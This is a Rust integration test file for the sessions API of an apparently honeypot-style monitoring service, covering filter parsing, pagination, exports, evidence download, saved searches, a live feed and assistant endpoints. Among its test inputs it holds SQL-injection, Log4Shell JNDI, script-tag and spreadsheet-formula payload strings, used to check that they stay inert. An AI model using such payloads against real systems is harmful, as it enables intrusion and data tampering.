//! Sessions: search with the filter grammar (valid, invalid, hostile, oversized), stable
//! pagination, exports, detail, evidence download, saved searches, the live feed with a slow
//! consumer, and the assistant's read-only endpoints.
//!
//! Events are synthetic (documentation addresses, invented URLs); no product behaviour is
//! claimed.

use super::common;

use std::net::{IpAddr, SocketAddr};
use std::sync::Arc;
use std::time::Duration;

use axum::body::Body;
use bytes::Bytes;
use common::{Harness, relaxed};
use http::{Method, Request, StatusCode};
use http_body_util::BodyExt;
use rsh_api::backend::StoreBackend;
use rsh_api::modules::live::{LiveEvent, LiveHub, LiveKind};
use rsh_api::modules::sessions::model::{MemorySessionStore, SessionStore, record_from_events};
use rsh_base::{ConnInfo, Env, TestEnv};
use rsh_core::event::{Dataset, Event, Url, UserAgent};
use rsh_core::ports::ObjectStore;
use rsh_core::ports::memory::{MemoryObjectStore, ObjectStoreLimits};
use rsh_core::vocab::AttackStage;
use rsh_core::{SessionId, Timestamp, TransactionId};
use serde_json::{Value, json};
use tower::ServiceExt;

const T0: i64 = common::START as i64;

struct S {
    h: Harness,
    store: Arc<dyn SessionStore>,
    sink: Sink,
    objects: Arc<MemoryObjectStore>,
    ids: rsh_base::TestEnv,
}

/// Where test sessions go: the in-memory session store, or (store backend) the events store
/// the session adapter reads.
enum Sink {
    Memory(Arc<MemorySessionStore>),
    Events(Arc<StoreBackend>),
}

impl Sink {
    fn insert(&self, rec: rsh_api::modules::sessions::model::SessionRecord) {
        match self {
            Sink::Memory(m) => m.insert(rec).unwrap(),
            Sink::Events(b) => common::seed_events(b, &rec),
        }
    }
}

async fn setup(config: rsh_api::ApiConfig) -> S {
    let objects = Arc::new(MemoryObjectStore::new(ObjectStoreLimits::default()));
    let o = objects.clone();
    let (h, store, sink) = if common::store_backend() {
        let h = Harness::build(config, move |b| b.with_port::<dyn ObjectStore>(o)).await;
        let backend = h.backend().unwrap();
        let store: Arc<dyn SessionStore> = backend.sessions();
        (h, store, Sink::Events(backend))
    } else {
        let mem = Arc::new(MemorySessionStore::default());
        let s = mem.clone();
        let h = Harness::build(config, move |b| {
            b.with_port::<dyn SessionStore>(s)
                .with_port::<dyn ObjectStore>(o)
        })
        .await;
        let store: Arc<dyn SessionStore> = mem.clone();
        (h, store, Sink::Memory(mem))
    };
    S {
        h,
        store,
        sink,
        objects,
        ids: rsh_base::TestEnv::new(common::START, 4242),
    }
}

struct Spec<'a> {
    at: i64,
    ip: &'a str,
    url: &'a str,
    ua: &'a str,
    vuln: Option<&'a str>,
}

fn session(s: &S, spec: Spec<'_>) -> SessionId {
    let sid = SessionId::generate(&s.ids);
    let mut e = Event::new(
        Timestamp::from_unix_seconds(spec.at).unwrap(),
        Dataset::Http,
    );
    let mut conn = ConnInfo::for_test();
    conn.peer = SocketAddr::new(spec.ip.parse::<IpAddr>().unwrap(), 50_000);
    conn.decoy_id = "dcy_01kc2v4m5d8y7q3w9e6r2t1y0u".into();
    conn.session_id = sid.to_string();
    e.set_conn(&conn);
    e.url = Some(Url {
        original: Some(spec.url.into()),
        ..Default::default()
    });
    e.user_agent = Some(UserAgent {
        original: Some(spec.ua.into()),
        ..Default::default()
    });
    if let Some(v) = spec.vuln {
        let a = e.attribution_mut();
        a.vuln = Some(vec![v.into()]);
        a.stage = Some(Some(AttackStage::Trigger));
    }
    let rec = record_from_events(sid, vec![(TransactionId::generate(&s.ids), e)]).unwrap();
    s.sink.insert(rec);
    sid
}

fn populate(s: &S, n: i64) -> Vec<SessionId> {
    (0..n)
        .map(|i| {
            let ip = format!("203.0.113.{}", i % 50);
            let vuln = if i % 3 == 0 {
                Some("CVE-2024-3400")
            } else {
                None
            };
            let ua = if i % 10 == 0 {
                "=HYPERLINK(\"http://x\")"
            } else {
                "curl/8.5.0"
            };
            session(
                s,
                Spec {
                    at: T0 + i * 60,
                    ip: &ip,
                    url: &format!("/remote/login?i={i}"),
                    ua,
                    vuln,
                },
            )
        })
        .collect()
}

fn items(r: &common::Resp) -> Vec<String> {
    r.json["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|i| i["id"].as_str().unwrap().to_owned())
        .collect()
}

fn enc(q: &str) -> String {
    let mut out = String::new();
    for b in q.bytes() {
        if b.is_ascii_alphanumeric() || b"-_.~".contains(&b) {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

#[tokio::test]
async fn search_with_the_filter_grammar() {
    let s = setup(relaxed()).await;
    let h = &s.h;
    let c = h.contract();
    populate(&s, 60);
    let vic = h.token("vic", &["viewer"]);
    let q = |q: &str| format!("/api/v1/sessions?limit=500&q={}", enc(q));
    let count = |r: &common::Resp| r.json["items"].as_array().unwrap().len();
    let r = h.get(&q("vuln:CVE-2024-3400"), &vic).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("searchSessions", &r);
    assert_eq!(count(&r), 20);
    assert_eq!(r.json["total"], 20);
    // .0–.3 from the first fifty sessions and again from the last ten.
    assert_eq!(count(&h.get(&q("source.ip:203.0.113.0/30"), &vic).await), 8);
    assert_eq!(
        count(
            &h.get(&q("source.ip:203.0.113.7 OR source.ip:203.0.113.8"), &vic)
                .await
        ),
        4
    );
    assert_eq!(count(&h.get(&q("NOT vuln:CVE-2024-3400"), &vic).await), 40);
    // Sessions 1 and 51 come from .1; only 51 has a vulnerability.
    assert_eq!(
        count(&h.get(&q("-vuln:* source.ip:203.0.113.1"), &vic).await),
        1
    );
    // Event columns match any transaction; free text searches URLs and user agents.
    assert_eq!(
        count(
            &h.get(&q("event.url.original:\"/remote/login?i=7\""), &vic)
                .await
        ),
        1
    );
    assert_eq!(
        count(&h.get(&q("event.user_agent.original:curl*"), &vic).await),
        54
    );
    assert_eq!(count(&h.get(&q("HYPERLINK"), &vic).await), 6);
    assert_eq!(
        count(&h.get(&q("started_at:>=2026-01-01T00:30:00Z"), &vic).await),
        30
    );
    let r = h
        .get(
            "/api/v1/sessions?from=2026-01-01T00:10:00Z&to=2026-01-01T00:20:00Z&sort=started_at",
            &vic,
        )
        .await;
    assert_eq!(count(&r), 10, "{}", r.text());
    // Sorting.
    let r = h
        .get("/api/v1/sessions?sort=-source.ip,started_at&limit=3", &vic)
        .await;
    c.check("searchSessions", &r);
    assert_eq!(r.json["items"][0]["source_ip"], "203.0.113.49");
    // The field catalog.
    let r = h.get("/api/v1/fields/searchSessions", &vic).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("getListFields", &r);
    assert!(r.text().contains("event.url.original"));
}

#[tokio::test]
async fn invalid_hostile_and_oversized_filters() {
    let s = setup(relaxed()).await;
    let h = &s.h;
    let c = h.contract();
    populate(&s, 5);
    let vic = h.token("vic", &["viewer"]);
    let bad = [
        "nosuchfield:1".to_owned(),
        "source.ip:".to_owned(),
        "(vuln:a".to_owned(),
        "vuln:a)".to_owned(),
        "AND".to_owned(),
        "destination.port:>abc".to_owned(),
        "started_at:>yesterday".to_owned(),
        "source.ip:300.1.2.3".to_owned(),
        "\"unterminated".to_owned(),
        "(".repeat(200) + "a" + &")".repeat(200),
        "NOT ".repeat(100) + "a",
        (0..200)
            .map(|i| format!("vuln:v{i}"))
            .collect::<Vec<_>>()
            .join(" OR "),
        format!("vuln:{}", "a".repeat(600)),
        format!("vuln:{}", "*a".repeat(20)),
        "a".repeat(4097),
    ];
    for q in &bad {
        let r = h.get(&format!("/api/v1/sessions?q={}", enc(q)), &vic).await;
        assert_eq!(r.status, StatusCode::BAD_REQUEST, "{q:.60}: {}", r.text());
        assert_eq!(r.code(), "invalid_filter", "{q:.60}");
        c.check("searchSessions", &r);
        assert!(
            r.json["errors"][0]["start"].is_number() || q.len() > 4096,
            "{}",
            r.text()
        );
    }
    // Injection-looking input is data, nothing else.
    for q in [
        "vuln:\"'; DROP TABLE sessions; --\"",
        "vuln:\"${jndi:ldap://x/a}\"",
        "\"<script>alert(1)</script>\"",
    ] {
        let r = h.get(&format!("/api/v1/sessions?q={}", enc(q)), &vic).await;
        assert_eq!(r.status, StatusCode::OK, "{q}: {}", r.text());
        assert_eq!(r.json["items"].as_array().unwrap().len(), 0);
    }
    // Unknown parameters, repeated parameters, bad limits, bad sorts and cursors.
    for qs in [
        "foo=1",
        "q=a&q=b",
        "limit=0",
        "limit=501",
        "limit=x",
        "sort=nosuch",
        "sort=a,b,c,d",
        "cursor=AAAA",
        "format=xml",
        "from=2026-02-01T00:00:00Z&to=2026-01-01T00:00:00Z",
    ] {
        let r = h.get(&format!("/api/v1/sessions?{qs}"), &vic).await;
        assert_eq!(r.status, StatusCode::BAD_REQUEST, "{qs}: {}", r.text());
        c.check("searchSessions", &r);
    }
    // An oversized URI is refused at the edge.
    let r = h
        .get(&format!("/api/v1/sessions?q={}", "a".repeat(9000)), &vic)
        .await;
    assert_eq!(r.status, StatusCode::URI_TOO_LONG);
    c.check("searchSessions", &r);
}

#[tokio::test]
async fn pagination_is_stable() {
    let s = setup(relaxed()).await;
    let h = &s.h;
    let originals = populate(&s, 50);
    let vic = h.token("vic", &["viewer"]);
    let mut seen = Vec::new();
    let mut url = "/api/v1/sessions?limit=7&sort=-started_at".to_owned();
    let mut pages = 0;
    loop {
        let r = h.get(&url, &vic).await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.text());
        seen.extend(items(&r));
        pages += 1;
        // Writes between pages do not shift the remaining pages.
        session(
            &s,
            Spec {
                at: T0 + 10_000 + pages,
                ip: "192.0.2.1",
                url: "/",
                ua: "x",
                vuln: None,
            },
        );
        match r.json["next_cursor"].as_str() {
            Some(c) => {
                url = format!(
                    "/api/v1/sessions?limit=7&sort=-started_at&cursor={}",
                    enc(c)
                )
            }
            None => break,
        }
    }
    let unique: std::collections::BTreeSet<&String> = seen.iter().collect();
    assert_eq!(unique.len(), seen.len(), "no duplicates");
    for id in &originals {
        assert!(seen.contains(&id.to_string()), "no misses");
    }
    // A cursor is bound to its query, and tampering is detected.
    let r = h
        .get("/api/v1/sessions?limit=2&sort=-started_at", &vic)
        .await;
    let cursor = r.json["next_cursor"].as_str().unwrap().to_owned();
    let r = h
        .get(
            &format!(
                "/api/v1/sessions?limit=2&sort=started_at&cursor={}",
                enc(&cursor)
            ),
            &vic,
        )
        .await;
    assert_eq!(r.code(), "invalid_cursor", "{}", r.text());
    let mut t = cursor.clone().into_bytes();
    t[3] = if t[3] == b'A' { b'B' } else { b'A' };
    let r = h
        .get(
            &format!(
                "/api/v1/sessions?limit=2&sort=-started_at&cursor={}",
                enc(&String::from_utf8(t).unwrap())
            ),
            &vic,
        )
        .await;
    assert_eq!(r.code(), "invalid_cursor", "{}", r.text());
}

#[tokio::test]
async fn exports_stream_every_row() {
    let s = setup(relaxed()).await;
    let h = &s.h;
    populate(&s, 30);
    let vic = h.token("vic", &["viewer"]);
    let r = h
        .get(
            "/api/v1/sessions?format=csv&q=source.ip:203.0.113.0/24",
            &vic,
        )
        .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    h.contract().check("searchSessions", &r);
    let text = r.text();
    let lines: Vec<&str> = text.lines().collect();
    assert_eq!(lines.len(), 31, "header and one row per session");
    assert!(lines[0].starts_with("id,"), "{}", lines[0]);
    // Exported values cannot become spreadsheet formulas.
    assert!(!text.lines().skip(1).any(|l| {
        l.split(',')
            .any(|c| c.starts_with('=') || c.starts_with("\"="))
    }));
    let r = h.get("/api/v1/sessions?format=jsonl&limit=1", &vic).await;
    assert_eq!(r.status, StatusCode::OK);
    h.contract().check("searchSessions", &r);
    let rows: Vec<Value> = r
        .text()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert_eq!(rows.len(), 30, "exports ignore the page size");
    let recs = h.audit.records();
    assert_eq!(
        recs.iter()
            .filter(|r| r.action == "searchSessions.export")
            .count(),
        2
    );
    // Every list exports.
    for path in [
        "/api/v1/decoys",
        "/api/v1/alerts",
        "/api/v1/credentials/attempts",
        "/api/v1/kill-switches",
    ] {
        let r = h.get(&format!("{path}?format=csv"), &vic).await;
        assert_eq!(r.status, StatusCode::OK, "{path}: {}", r.text());
        assert!(r.text().starts_with("id"), "{path}: {}", r.text());
    }
}

#[tokio::test]
async fn detail_and_evidence() {
    let s = setup(relaxed()).await;
    let h = &s.h;
    let c = h.contract();
    let sid = session(
        &s,
        Spec {
            at: T0,
            ip: "203.0.113.9",
            url: "/a",
            ua: "x",
            vuln: Some("CVE-2024-3400"),
        },
    );
    let vic = h.token("vic", &["viewer"]);
    let ann = h.token("ann", &["analyst"]);
    let r = h.get(&format!("/api/v1/sessions/{sid}"), &vic).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("getSession", &r);
    assert_eq!(r.json["transactions"].as_array().unwrap().len(), 1);
    assert_eq!(r.json["max_stage"], "trigger");
    let r = h
        .get(
            &format!("/api/v1/sessions/{}", SessionId::generate(&s.ids)),
            &vic,
        )
        .await;
    assert_eq!(r.status, StatusCode::NOT_FOUND);
    c.check("getSession", &r);
    let r = h.get("/api/v1/sessions/not-an-id", &vic).await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);
    c.check("getSession", &r);
    // Evidence download: by hash, audited, verified.
    let stored = s
        .objects
        .put(Bytes::from_static(b"\xd4\xc3\xb2\xa1pcap"))
        .await
        .unwrap();
    common::built(h, stored.sha256).await;
    let path = format!("/api/v1/objects/{}", stored.sha256.to_hex());
    assert_eq!(h.get(&path, &vic).await.status, StatusCode::FORBIDDEN);
    let r = h.get(&path, &ann).await;
    assert_eq!(r.status, StatusCode::OK);
    c.check("downloadObject", &r);
    assert_eq!(r.bytes, b"\xd4\xc3\xb2\xa1pcap");
    assert!(
        r.headers["digest"]
            .to_str()
            .unwrap()
            .starts_with("sha-256=")
    );
    assert_eq!(r.headers["content-type"], "application/octet-stream");
    let recs = h.audit.records();
    let mut downloads = recs.iter().filter(|r| r.action == "downloadObject");
    assert_eq!(
        downloads.next().unwrap().actor.id,
        "user:vic",
        "the refusal is audited"
    );
    assert_eq!(downloads.next().unwrap().actor.id, "user:ann");
    let r = h
        .get(&format!("/api/v1/objects/{}", "0".repeat(64)), &ann)
        .await;
    assert_eq!(r.status, StatusCode::NOT_FOUND);
    c.check("downloadObject", &r);
}

#[tokio::test]
async fn saved_searches_belong_to_their_owner() {
    let s = setup(relaxed()).await;
    let h = &s.h;
    let c = h.contract();
    let ann = h.token("ann", &["analyst"]);
    let bob = h.token("bob", &["analyst"]);
    let r = h
        .post(
            "/api/v1/saved-searches",
            &ann,
            json!({"name": "vpn", "operation_id": "searchSessions", "q": "vuln:("}),
        )
        .await;
    assert_eq!(r.status, StatusCode::UNPROCESSABLE_ENTITY, "{}", r.text());
    c.check("createSavedSearch", &r);
    let r = h
        .post(
            "/api/v1/saved-searches",
            &ann,
            json!({"name": "vpn", "operation_id": "getSession", "q": "a"}),
        )
        .await;
    assert_eq!(r.status, StatusCode::UNPROCESSABLE_ENTITY);
    let r = h
        .post("/api/v1/saved-searches", &ann, json!({"name": "vpn", "operation_id": "searchSessions", "q": "vuln:CVE-2024-3400", "sort": "-started_at"}))
        .await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.text());
    c.check("createSavedSearch", &r);
    let id = r.json["id"].as_str().unwrap().to_owned();
    let p = format!("/api/v1/saved-searches/{id}");
    assert_eq!(
        h.get(&p, &bob).await.status,
        StatusCode::NOT_FOUND,
        "private by default"
    );
    assert!(items(&h.get("/api/v1/saved-searches", &bob).await).is_empty());
    let cur = h.get(&p, &ann).await;
    c.check("getSavedSearch", &cur);
    let mut spec = cur.json["spec"].clone();
    spec["shared"] = json!(true);
    let r = h
        .call_with(
            Method::PUT,
            &p,
            Some(&ann),
            Some(spec.clone()),
            &[("if-match", &cur.etag())],
        )
        .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("replaceSavedSearch", &r);
    assert_eq!(h.get(&p, &bob).await.status, StatusCode::OK, "shared");
    let r = h.get("/api/v1/saved-searches", &bob).await;
    c.check("listSavedSearches", &r);
    assert_eq!(items(&r).len(), 1);
    let r = h
        .call_with(
            Method::PUT,
            &p,
            Some(&bob),
            Some(spec),
            &[("if-match", &h.get(&p, &bob).await.etag())],
        )
        .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert_eq!(r.code(), "not_owner");
    c.check("replaceSavedSearch", &r);
    let r = h
        .call_with(
            Method::DELETE,
            &p,
            Some(&ann),
            None,
            &[("if-match", &h.get(&p, &ann).await.etag())],
        )
        .await;
    assert_eq!(r.status, StatusCode::NO_CONTENT, "{}", r.text());
    c.check("deleteSavedSearch", &r);
}

async fn next_text(body: &mut Body, want: &str) -> String {
    let mut acc = String::new();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
    while !acc.contains(want) {
        let frame = tokio::time::timeout_at(deadline, body.frame())
            .await
            .expect("event arrives")
            .unwrap()
            .unwrap();
        if let Ok(d) = frame.into_data() {
            acc.push_str(&String::from_utf8_lossy(&d));
        }
    }
    acc
}

fn live(s: &S, ip: &str) -> LiveEvent {
    let sid = session(
        s,
        Spec {
            at: T0,
            ip,
            url: "/live",
            ua: "x",
            vuln: None,
        },
    );
    let query =
        rsh_api::list::ListQuery::all(rsh_api::modules::sessions::model::session_fields(), 1000);
    let page = futures::executor::block_on(s.store.search(&query)).unwrap();
    let summary = page.items.into_iter().find(|x| x.id == sid).unwrap();
    LiveEvent {
        kind: LiveKind::SessionStarted,
        at: Timestamp::from_unix_seconds(T0).unwrap(),
        session: summary,
    }
}

#[tokio::test]
async fn live_feed_with_a_slow_consumer() {
    let mut config = relaxed();
    config.stream.buffer = 4;
    config.stream.max_per_principal = 2;
    let s = setup(config).await;
    let h = &s.h;
    let vic = h.token("vic", &["viewer"]);
    let hub = h.app.port::<LiveHub>().unwrap();
    let open = |q: &str| {
        Request::builder()
            .uri(format!("/api/v1/live/sessions?q={}", enc(q)))
            .header("authorization", format!("Bearer {vic}"))
            .body(Body::empty())
            .unwrap()
    };
    let resp = h
        .app
        .router()
        .oneshot(open("source.ip:203.0.113.0/24"))
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    assert_eq!(resp.headers()["content-type"], "text/event-stream");
    let mut body = resp.into_body();
    // The filter applies.
    assert_eq!(hub.publish(live(&s, "192.0.2.1")).delivered, 0);
    assert_eq!(hub.publish(live(&s, "203.0.113.1")).delivered, 1);
    let text = next_text(&mut body, "event: session").await;
    assert!(text.contains("203.0.113.1"), "{text}");
    // The consumer stops reading: the publisher never blocks, the excess is dropped and counted.
    let mut dropped = 0;
    for i in 0..50 {
        dropped += hub
            .publish(live(&s, &format!("203.0.113.{}", i % 200)))
            .dropped;
    }
    assert!(dropped > 30, "{dropped}");
    let text = next_text(&mut body, "event: lagged").await;
    assert!(text.contains("\"dropped\":"), "{text}");
    // Per-principal cap.
    let second = h.app.router().oneshot(open("vuln:*")).await.unwrap();
    assert_eq!(second.status(), StatusCode::OK);
    let third = h.app.router().oneshot(open("vuln:*")).await.unwrap();
    assert_eq!(third.status(), StatusCode::TOO_MANY_REQUESTS);
    // Disconnected clients free their slot even when nothing is published to them.
    drop(second);
    drop(body);
    let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
    while hub.subscribers() > 0 {
        assert!(
            tokio::time::Instant::now() < deadline,
            "subscriptions leaked: {}",
            hub.subscribers()
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    // A bad filter is refused before streaming.
    let bad = h.app.router().oneshot(open("source.ip:(")).await.unwrap();
    assert_eq!(bad.status(), StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn assistant_endpoints() {
    let s = setup(relaxed()).await;
    let h = &s.h;
    let c = h.contract();
    populate(&s, 60);
    let vic = h.token("vic", &["viewer"]);
    let r = h.get("/api/v1/assist/addresses/203.0.113.3", &vic).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("assistLookupAddress", &r);
    assert_eq!(r.json["activity"]["sessions"], 2);
    assert_eq!(r.json["activity"]["recent"].as_array().unwrap().len(), 2);
    let r = h
        .get(
            "/api/v1/assist/exploits/CVE-2024-3400?from=2026-01-01T00:00:00Z",
            &vic,
        )
        .await;
    c.check("assistExploitActivity", &r);
    assert_eq!(r.json["activity"]["sessions"], 20);
    assert_eq!(r.json["activity"]["max_stage"], "trigger");
    assert!(r.json["activity"]["sources"].as_array().unwrap().len() <= 20);
    let r = h.get("/api/v1/assist/exploits/a%20b", &vic).await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);
    c.check("assistExploitActivity", &r);
    let r = h
        .get(
            &format!(
                "/api/v1/assist/actors/{}",
                rsh_core::ActorId::generate(&s.ids)
            ),
            &vic,
        )
        .await;
    assert_eq!(r.status, StatusCode::OK);
    c.check("assistGetActor", &r);
    assert_eq!(r.json["activity"]["sessions"], 0);
    let r = h
        .get("/api/v1/assist/sessions?q=vuln:CVE-2024-3400&limit=5", &vic)
        .await;
    c.check("assistSearchSessions", &r);
    assert_eq!(r.json["items"].as_array().unwrap().len(), 5);
    assert!(r.json["items"][0].get("transactions").is_none());
    let r = h.get("/api/v1/assist/addresses/not-an-ip", &vic).await;
    assert_eq!(r.status, StatusCode::BAD_REQUEST);
    let r = h.get("/api/v1/assist/addresses/203.0.113.3?from=2026-02-01T00:00:00Z&to=2026-01-01T00:00:00Z", &vic).await;
    assert_eq!(r.code(), "invalid_time_range");
    c.check("assistLookupAddress", &r);

    // At most 90 days per call, on every assistant operation.
    for path in [
        // Longer than a `Duration` of nanoseconds can say (about 584 years).
        "/api/v1/assist/addresses/203.0.113.3?from=0001-01-01T00:00:00Z",
        "/api/v1/assist/sessions?from=1000-01-01T00:00:00Z&to=2026-01-01T00:00:00Z",
        "/api/v1/assist/addresses/203.0.113.3?from=2025-06-01T00:00:00Z&to=2026-01-01T00:00:00Z",
        "/api/v1/assist/exploits/CVE-2024-3400?from=2025-06-01T00:00:00Z",
        "/api/v1/assist/sessions?from=2025-06-01T00:00:00Z&to=2026-01-01T00:00:00Z",
    ] {
        let r = h.get(path, &vic).await;
        assert_eq!(r.code(), "invalid_time_range", "{path}: {}", r.text());
    }
    // No bulk export for the assistant.
    for f in ["csv", "jsonl"] {
        let r = h
            .get(&format!("/api/v1/assist/sessions?format={f}"), &vic)
            .await;
        assert_eq!(r.code(), "invalid_parameter", "{f}: {}", r.text());
        c.check("assistSearchSessions", &r);
    }
    // Every successful call is audited, one record per call, without the answer.
    let audited = |op: &str| {
        h.audit
            .records()
            .iter()
            .filter(|r| r.action == op && r.error.is_none())
            .count()
    };
    let before: Vec<usize> = [
        "assistLookupAddress",
        "assistExploitActivity",
        "assistGetActor",
        "assistSearchSessions",
    ]
    .iter()
    .map(|op| audited(op))
    .collect();
    for path in [
        "/api/v1/assist/addresses/203.0.113.3".to_owned(),
        "/api/v1/assist/exploits/CVE-2024-3400".to_owned(),
        format!(
            "/api/v1/assist/actors/{}",
            rsh_core::ActorId::generate(&s.ids)
        ),
        "/api/v1/assist/sessions?limit=2".to_owned(),
    ] {
        let r = h.get(&path, &vic).await;
        assert_eq!(r.status, StatusCode::OK, "{path}: {}", r.text());
    }
    for (op, n) in [
        "assistLookupAddress",
        "assistExploitActivity",
        "assistGetActor",
        "assistSearchSessions",
    ]
    .iter()
    .zip(before)
    {
        assert_eq!(audited(op), n + 1, "{op}");
    }
}

/// On the stores a search is bounded however long the range asked for is, also longer than
/// a `Duration` of nanoseconds can say (about 584 years).
#[tokio::test]
async fn a_range_of_centuries_is_refused_by_the_store_searches() {
    let env: Arc<dyn Env> = Arc::new(TestEnv::new(common::START, 3));
    let backend = Arc::new(StoreBackend::memory(env));
    let h = Harness::build_on(backend, relaxed(), |b| b).await;
    let vic = h.token("vic", &["viewer"]);
    for path in [
        "/api/v1/sessions?from=0001-01-01T00:00:00Z",
        "/api/v1/sessions?q=started_at%3A%3E%3D0001-01-01T00%3A00%3A00Z",
        "/api/v1/credentials/attempts?from=0001-01-01T00:00:00Z",
        "/api/v1/credentials/attempts?q=at%3A%3E%3D0001-01-01T00%3A00%3A00Z",
    ] {
        let r = h.get(path, &vic).await;
        assert_eq!(r.status, StatusCode::BAD_REQUEST, "{path}: {}", r.text());
        assert_eq!(r.code(), "invalid_time_range", "{path}: {}", r.text());
    }
}
